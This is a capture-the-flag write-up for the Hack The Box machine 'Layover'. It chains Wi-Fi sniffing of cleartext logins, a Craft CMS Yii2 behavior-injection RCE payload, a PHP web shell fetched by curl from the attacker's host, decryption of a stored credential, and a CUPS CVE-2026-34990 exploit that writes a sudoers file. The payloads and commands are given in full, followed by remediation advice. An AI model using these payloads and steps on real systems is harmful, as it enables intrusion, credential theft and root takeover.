# HTB Layover — Write-up

## Overview

**Machine:** Layover  
**Platform:** Hack The Box, Season 12  
**Target:** `10.129.188.159`  
**Operating system:** Linux / Ubuntu container  
**Difficulty themes:** Wireless sniffing, cleartext credentials, Craft CMS RCE, secret decryption, credential reuse, CUPS local privilege escalation

Layover begins on an RDP-accessible jump box rather than on the final target. The jump box has two wireless interfaces and unrestricted `sudo`, but the actual flags are hosted on a separate system reachable through an airport passenger Wi-Fi network.

The complete attack chain is:

```text
Contractor credentials
        |
        v
RDP access to airside-ws01
        |
        +--> Root on the jump box through sudo
        |
        v
Connect to open HTB International WiFi
        |
        +--> Sniff Jenny's cleartext HTTP login
        |
        v
Craft CMS content-editor account
        |
        +--> Yii2 AttributeTypecastBehavior injection
        +--> Blind command execution as www-data
        |
        v
Craft security key + database credentials
        |
        +--> Decrypt aporter's mail-relay password
        |
        v
SSH as aporter --> user flag
        |
        +--> CUPS Local-token disclosure
        +--> Root file write through a file:// print queue
        |
        v
Passwordless sudo --> root flag
```

## Flags

```text
User: 7a3f1c8c76c4aa58f56c0a6d232312fe
Root: e69e7608f2cd83b1a195c1af2cef11d9
```

---

## 1. Initial access and reconnaissance

The supplied credentials were:

```text
contractor / Contractor2026!
```

An external service scan showed only SSH and RDP exposed:

```bash
nmap -sC -sV -p- 10.129.188.159
```

The relevant result was:

```text
22/tcp   open  ssh
3389/tcp open  ms-wbt-server
```

The contractor password did not authenticate over SSH, but it worked over RDP:

```bash
xfreerdp3 \
  /v:10.129.188.159 \
  /u:contractor \
  /p:'Contractor2026!' \
  /cert:ignore
```

The desktop belonged to `airside-ws01`, an Ubuntu XFCE jump box. A local privilege check showed that `contractor` could run every command through `sudo`:

```bash
sudo -l
sudo -i
```

The effective result was:

```text
User contractor may run the following commands on airside-ws01:
    (ALL : ALL) ALL
```

This provided root on the **jump box only**, not on the machine containing the flags.

Local network enumeration revealed an Ethernet interface used for RDP and two wireless interfaces:

```bash
ip -br address
nmcli device
iw dev
```

Relevant interfaces:

```text
eth0   10.159.143.45/24
wlan2  disconnected
wlan3  disconnected
```

A custom process, `/usr/local/bin/layover-portal-watch`, provided another strong hint that Wi-Fi was the intended route. It watched NetworkManager and opened Chromium at the airport captive portal whenever a wireless connection was established.

---

## 2. Joining the airport Wi-Fi network

A direct wireless scan identified the passenger network:

```bash
iw dev wlan3 scan
```

The important result was:

```text
SSID: HTB International WiFi
freq: 2437.0
capability: ESS
```

The absence of a WPA/RSN information element indicated an open network. Channel 6 (`2437 MHz`) was used for the later packet capture.

I connected `wlan2` and reserved `wlan3` for monitor mode:

```bash
nmcli device wifi connect "HTB International WiFi" ifname wlan2
ip -br address show wlan2
ip route
```

The jump box received:

```text
wlan2  10.13.37.182/24
```

The wireless gateway and web application were identified through DNS:

```bash
getent hosts wifi.international.htb
getent hosts portal.international.htb
```

```text
10.13.37.1   wifi.international.htb
10.13.37.10  portal.international.htb
```

The captive portal advertised an employee application:

```text
http://portal.international.htb/miles/
```

Its login form submitted a username and password to `/miles/login.php` over ordinary HTTP. This was significant: the wireless network had no layer-2 encryption, and the application added no transport encryption either. Any client able to capture wireless traffic could recover submitted credentials.

---

## 3. Sniffing cleartext credentials

Promiscuous mode on an associated interface is not sufficient for this task. Monitor mode allows the second adapter to receive other clients' 802.11 data frames without associating it to the network.

I disabled NetworkManager's management of `wlan3`, changed its type, and tuned it to channel 6:

```bash
nmcli device set wlan3 managed no
ip link set wlan3 down
iw dev wlan3 set type monitor
ip link set wlan3 up
iw dev wlan3 set channel 6
```

The interface then appeared as:

```text
Interface wlan3
    type monitor
    channel 6 (2437 MHz)
```

I captured HTTP traffic and included packet payloads in the output:

```bash
tcpdump -i wlan3 -nn -s0 -A 'tcp port 80'
```

After a short wait, another wireless client at `10.13.37.132` submitted a Miles login:

```http
POST /miles/login.php HTTP/1.1
Host: portal.international.htb
Content-Type: application/x-www-form-urlencoded

username=jenny&password=Fl1ghtDeck2026!
```

Recovered credentials:

```text
jenny / Fl1ghtDeck2026!
```

No cryptographic attack was necessary. The credentials were exposed because both the wireless network and the HTTP application transmitted them without encryption.

---

## 4. Authenticating to Craft CMS

The same credentials worked on the Craft CMS control panel:

```text
http://portal.international.htb/admin
```

Jenny was a low-privileged content editor, not an administrator. Nevertheless, her session was enough to reach the vulnerable element-search action.

For scripted requests, authentication required three details:

1. Preserve the session cookies.
2. Extract `Craft.csrfTokenValue` from the login page.
3. Submit the account name as `loginName` and include the CSRF token.

A minimal Python login routine looks like this:

```python
import re
import requests

BASE = "http://portal.international.htb"
s = requests.Session()

r = s.get(BASE + "/admin/login")
token = re.search(r'"csrfTokenValue":"([^"]+)"', r.text).group(1)

r = s.post(
    BASE + "/index.php?p=admin/actions/users/login",
    data={
        "CRAFT_CSRF_TOKEN": token,
        "loginName": "jenny",
        "password": "Fl1ghtDeck2026!",
    },
    headers={
        "X-Requested-With": "XMLHttpRequest",
        "Accept": "application/json",
    },
)

r.raise_for_status()
token = r.json()["csrfTokenValue"]
```

The returned user object confirmed:

```json
{
  "username": "jenny",
  "admin": false,
  "fullName": "Jenny Crawford"
}
```

The control panel and application metadata identified the installation as **Craft CMS 5.9.8**.

---

## 5. Blind RCE through Yii2 behavior injection

### 5.1 Vulnerability explanation

The element-search endpoint accepted a JSON `condition` object that was converted into Craft/Yii condition classes. Insufficient cleansing of this configuration allowed special Yii object-construction directives to survive:

- `as <name>` attaches a behavior to a component.
- `on <event>` registers an event handler.
- `__class` chooses the class to instantiate.
- `__construct()` supplies constructor arguments.

The payload attaches `yii\behaviors\AttributeTypecastBehavior` and configures its `typecastBeforeSave` callable as:

```text
Psy\Readline\Hoa\ConsoleProcessus::execute
```

A wildcard event handler, `"on *": "self::beforeSave"`, then causes the behavior's `beforeSave()` method to run when an event fires. This reaches the attacker-selected callable with an attacker-controlled command string.

The command passes through `escapeshellcmd()`, which constrains shell metacharacters. A single executable with arguments still works, however, making commands such as `sleep` and `curl` useful.

### 5.2 Payload

The core request body was:

```json
{
  "elementType": "craft\\elements\\Category",
  "siteId": 1,
  "search": "",
  "condition": {
    "class": "craft\\elements\\conditions\\ElementCondition",
    "elementType": "craft\\elements\\Category",
    "fieldLayouts": [
      {
        "as rce": {
          "__class": "yii\\behaviors\\AttributeTypecastBehavior",
          "__construct()": [
            {
              "attributeTypes": {
                "typecastBeforeSave": [
                  "Psy\\Readline\\Hoa\\ConsoleProcessus",
                  "execute"
                ]
              },
              "typecastBeforeSave": "sleep 3"
            }
          ]
        },
        "on *": "self::beforeSave"
      }
    ]
  }
}
```

It was sent to:

```text
POST /admin/actions/element-search/search
Content-Type: application/json
Accept: application/json
X-Requested-With: XMLHttpRequest
X-CSRF-Token: <current token>
```

Using the authenticated session from the previous section:

```python
r = s.post(
    BASE + "/admin/actions/element-search/search",
    json=payload,
    headers={
        "X-CSRF-Token": token,
        "X-Requested-With": "XMLHttpRequest",
        "Accept": "application/json",
    },
    timeout=90,
)
```

The `sleep 3` test delayed the response by approximately three seconds, confirming blind command execution:

```text
elapsed 3.17 status 500
{"name":"Exception","message":"A server error occurred.","code":0}
```

The HTTP 500 response did not indicate failure; the delay was the useful signal.

---

## 6. Turning blind execution into a web shell

Although arbitrary file reads were possible with blind `curl --data-binary @file` requests, a small PHP shell made subsequent enumeration more direct.

On the jump box, I created a file to serve over HTTP:

```bash
mkdir -p /tmp/www
cat > /tmp/www/shell.php <<'EOF'
<?php system($_GET["cmd"]); ?>
EOF

python3 -m http.server 8080 --directory /tmp/www
```

I then replaced `sleep 3` in the RCE payload with:

```bash
curl http://10.13.37.182:8080/shell.php \
  --output /var/www/portal/web/assets/shell.php
```

The jump box HTTP log confirmed that the portal server downloaded the file:

```text
10.13.37.10 - - "GET /shell.php HTTP/1.1" 200
```

The new shell was accessible under the existing assets directory:

```bash
curl -sS -G \
  http://portal.international.htb/assets/shell.php \
  --data-urlencode 'cmd=id'
```

Output:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This established repeatable command execution on `10.13.37.10` as `www-data`.

---

## 7. Recovering and decrypting the service credential

### 7.1 Craft configuration

The application's environment file was readable through the shell:

```bash
curl -sS -G \
  http://portal.international.htb/assets/shell.php \
  --data-urlencode 'cmd=cat /var/www/portal/.env'
```

Important values:

```text
CRAFT_SECURITY_KEY=IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_DATABASE=craft
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=CraftDB_pw_2026
```

This exposed both the database credentials and the key used by Craft's cryptographic functions.

### 7.2 Encrypted mail-relay setting

A custom table contained the mail-relay configuration:

```bash
mysql -u craftuser -pCraftDB_pw_2026 craft \
  -e 'SELECT * FROM htbairways_settings'
```

Relevant rows:

```text
mailRelayHost      mail.htbairways.htb
mailRelayPort      587
mailRelayUser      aporter
mailRelayPassword  u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0...
```

The password was not merely Base64-encoded plaintext. It was an encrypted Yii value, but the application security key required to decrypt it was already present in `.env`.

### 7.3 Decryption with Yii's own implementation

Rather than reimplementing Yii's encryption format, I invoked `yii\base\Security::decryptByKey()` through the application's installed Composer dependencies:

```php
<?php
require '/var/www/portal/vendor/autoload.php';

$security = new yii\base\Security();
$blob = '<full mailRelayPassword value>';
$key = 'IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr';

echo $security->decryptByKey(
    base64_decode($blob),
    $key
), "\n";
```

Running this on the portal server returned:

```text
Skyp0rt_Relay!26
```

The resulting credential pair was:

```text
aporter / Skyp0rt_Relay!26
```

This stage chained two common secret-management failures: encrypted data was stored in the database, while its decryption key and database credentials were available together in the web application's environment.

---

## 8. SSH access and the user flag

The mail-relay password had been reused for the `aporter` system account:

```bash
sshpass -p 'Skyp0rt_Relay!26' ssh \
  -o StrictHostKeyChecking=no \
  aporter@10.13.37.10
```

Verification and flag retrieval:

```bash
id
cat /home/aporter/user.txt
```

Output:

```text
uid=1001(aporter) gid=1001(aporter) groups=1001(aporter)
7a3f1c8c76c4aa58f56c0a6d232312fe
```

**User flag captured.**

Local service enumeration then showed that CUPS was available only on loopback:

```bash
ss -ltn
cups-config --version
```

```text
LISTEN 127.0.0.1:631
LISTEN [::1]:631
2.4.16
```

That version was vulnerable to **CVE-2026-34990**, a local privilege escalation involving CUPS Local authentication-token disclosure and a root file write.

---

## 9. Root through CUPS CVE-2026-34990

### 9.1 How the exploit works

The exploit has two main stages.

**Stage 1: Capture a CUPS Local token**

1. A rogue IPP server listens on `127.0.0.1:9189`.
2. The attacker asks CUPS to create a local printer whose backend points to that rogue server.
3. The rogue server responds with `401 Unauthorized` and a `WWW-Authenticate: Local` challenge.
4. CUPS retries with its own privileged authorization material:

   ```http
   Authorization: Local <token>
   ```

5. The rogue server captures this token.

**Stage 2: Write a sudoers fragment as root**

Using the captured token, the exploit creates a persistent raw print queue with a `file://` device URI targeting:

```text
/etc/sudoers.d/aporter-pwn
```

It enables the queue and submits a gzip-compressed raw print job containing:

```text
aporter ALL=(ALL) NOPASSWD: ALL
```

Because `cupsd` is running with root privileges, the print backend writes the attacker-controlled document to the privileged path. Setting `printer-is-temporary=false` is important to the exploit's `FileDevice` policy bypass.

### 9.2 Running the proof of concept

I used the standard-library-only proof of concept from:

```text
https://github.com/predyy/CVE-2026-34990
```

After transferring `poc.py` to the portal server, I executed it as `aporter`:

```bash
python3 /tmp/poc.py
```

Observed output:

```text
[*] CVE-2026-34990 | user=aporter | cupsd=127.0.0.1:631
[*] coercing cupsd → rogue server ...
[+] captured token: 56ECF123CC72150A3BA70B752FBEDEF3
[*] writing sudoers ...
[+] wrote /etc/sudoers.d/aporter-pwn
[+] ROOT: uid=0(root) gid=0(root) groups=0(root)
[*] run: sudo -i
```

Finally:

```bash
sudo -n cat /root/root.txt
```

Output:

```text
e69e7608f2cd83b1a195c1af2cef11d9
```

**Root flag captured. Machine completed.**

---

## 10. Remediation

### Wireless and web applications

- Replace open wireless networks with WPA2/WPA3, preferably Enterprise authentication for staff networks.
- Do not treat a captive portal as a substitute for wireless encryption.
- Enforce HTTPS with HSTS for every authenticated application, including internal and employee-only sites.
- Separate passenger and staff systems with network segmentation and firewall policy.

### Craft CMS and secret management

- Upgrade Craft CMS to a release that cleanses condition configuration before object construction.
- Restrict access to administrative actions according to the principle of least privilege.
- Treat behavior attachment, event registration, and dynamic class construction as dangerous operations on untrusted input.
- Keep decryption keys separate from the encrypted data and database credentials they protect.
- Use a dedicated secrets manager where possible, and rotate exposed keys and credentials immediately.
- Prevent service-account passwords from being reused for interactive system accounts.

### CUPS and local services

- Upgrade CUPS to a version containing the CVE-2026-34990 fix.
- Disable CUPS on systems that do not require printing.
- Do not expose CUPS administration to untrusted local users.
- Restrict `file://` device URIs and monitor unexpected persistent print queues.
- Audit `/etc/sudoers.d/` for unauthorized changes and alert on new printer creation or suspicious loopback IPP callbacks.

---

## 11. Key lessons

1. **A jump box is not the final target.** Root on `airside-ws01` only enabled further network access; the flags remained on `10.13.37.10`.
2. **Open Wi-Fi exposes more than web browsing.** A cleartext employee login on an unencrypted network provided the first real credential pivot.
3. **Low-privileged CMS access can still be dangerous.** Jenny was not an administrator, but an insufficiently protected condition-hydration path provided server-side command execution.
4. **Blind RCE is still RCE.** A delayed `sleep` confirmed execution, and `curl` converted it into a convenient web shell without requiring shell metacharacters.
5. **Encryption fails when keys travel with ciphertext.** The database value was protected, but `.env` exposed both the key and the database credentials.
6. **Credential reuse turns application secrets into host access.** The mail-relay password also authenticated `aporter` over SSH.
7. **Loopback services are part of the attack surface.** CUPS was not externally reachable, yet a local account was enough to capture its token and obtain a root file write.

## References

- Supplied Layover guide: <https://thecybertrack.com/htb-layover-writeup-hack-the-box-season-12/>
- Additional Layover walkthrough: <https://bitr1ft.github.io/layover.html>
- Craft CMS behavior-injection advisory: <https://github.com/craftcms/cms/security/advisories/GHSA-255j-qw47-wjh5>
- CUPS CVE-2026-34990 proof of concept: <https://github.com/predyy/CVE-2026-34990>
